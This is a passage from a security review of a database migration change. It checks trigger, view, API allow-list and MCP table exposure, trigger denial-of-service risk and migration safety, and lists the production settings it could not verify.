  Every table the runtime "ensure" code would create exists in 0000/0001/0002 (checked programmatically: 0 missing tables;
  all 31 `ADD COLUMN IF NOT EXISTS` columns exist). No template literal starts with a guarded DDL and then carries
  DML/other statements that would be silently skipped (checked all four backends). No runtime DDL outside the guarded
  forms exists. Auth/API-key paths fail closed if a table were missing (e.g. `routes/external.js:123-125` 401/500, never allow).
  `media.data` is already nullable in the baseline, so the skipped `DROP NOT NULL` changes nothing. The 4 copies are identical.
- **New triggers/views leaking data:** `/api/v1` is an allow-list (`routes/external.js:64-87`) without `people`,
  `data_rule_breaks`, `adf_*`, `sales.*`, `crm.*`, and strips `lead_id/person_id/manager_id/assistant_manager_id`
  (`:92`). MCP `query_table`/`data_catalog` read only `public` BASE TABLEs and explicitly drop `people`, `funnels`,
  `data_rule_breaks` and the four new columns (`routes/mcp-tools.js:585-590`); the `sales`/`crm` views are neither
  `public` nor base tables. NADI and the rest of `admin-backend/src` reference none of the new objects. New tables that MCP
  can now read: `adf_*` (empty on main — nothing writes them), `agent_setter_log` (lead phone + setter id, same class of data
  as `lead_assignments`), `schema_migrations` — no new exposure. The new schemas `sales`/`crm` get no GRANTs, so other roles on
  the shared server have no USAGE; the new `public` functions are SECURITY INVOKER with schema-qualified table references, so
  executing them from another role reads nothing.
- **Trigger DoS by a low-privilege writer:** `leads_claim_loose_rows` runs 6 UPDATEs per new lead, all on indexed columns
  (`payments`/`submissions` from 0012, `lead_arrivals_phone_at`, `pennovate_orders_phone`, partial indexes from 0008).
  `fill_lead_id` is one PK lookup. Rule triggers fire only on out-of-list values (WHEN clause). Public lead creation cannot
  choose those values. No unbounded work per request found (other than I-N26-8's lock coupling).
- **`ON UPDATE CASCADE`**: no endpoint changes `leads.phone`, so it cannot be used to move history.
- **Baseline 0000**: generated with `--no-owner --no-privileges`; no SECURITY DEFINER, grants, extensions or functions.
- **Migrate transactions**: each file is atomic, `ROLLBACK` on error, failure fails the deploy and restores old code;
  the `--deploy` baseline path refuses to record 0000 unless every baseline table exists.
- **`schema-baseline.mjs` / `schema-check.mjs`**: read-only dumps (`default_transaction_read_only=on`), local tools,
  not run in CI. (Minor: the connection string, with password, is passed to `pg_dump` on the command line and is visible
  in the local process list while it runs.)
- **`jit=off`** startup option and pool keepalive settings: no security impact.

### Could not check

- Live values: `PGPOOL_MAX`, `DATABASE_SSL`, `sslmode` in prod/staging `.env`; the server's SSL setting; `vsl_app` grants /
  ownership / connection limit; whether `CONNECT` on the database is revoked from `PUBLIC` on the shared server; DB backups.
- Actual trigger names/OIDs in production for I-N26-2 (reasoned from creation order; confirm with
  `SELECT t.tgname, c.conname FROM pg_trigger t JOIN pg_constraint c ON c.oid = t.tgconstraint WHERE t.tgrelid = 'public.leads'::regclass AND c.conname LIKE 'meet_recordings%' ORDER BY t.tgname`).

---
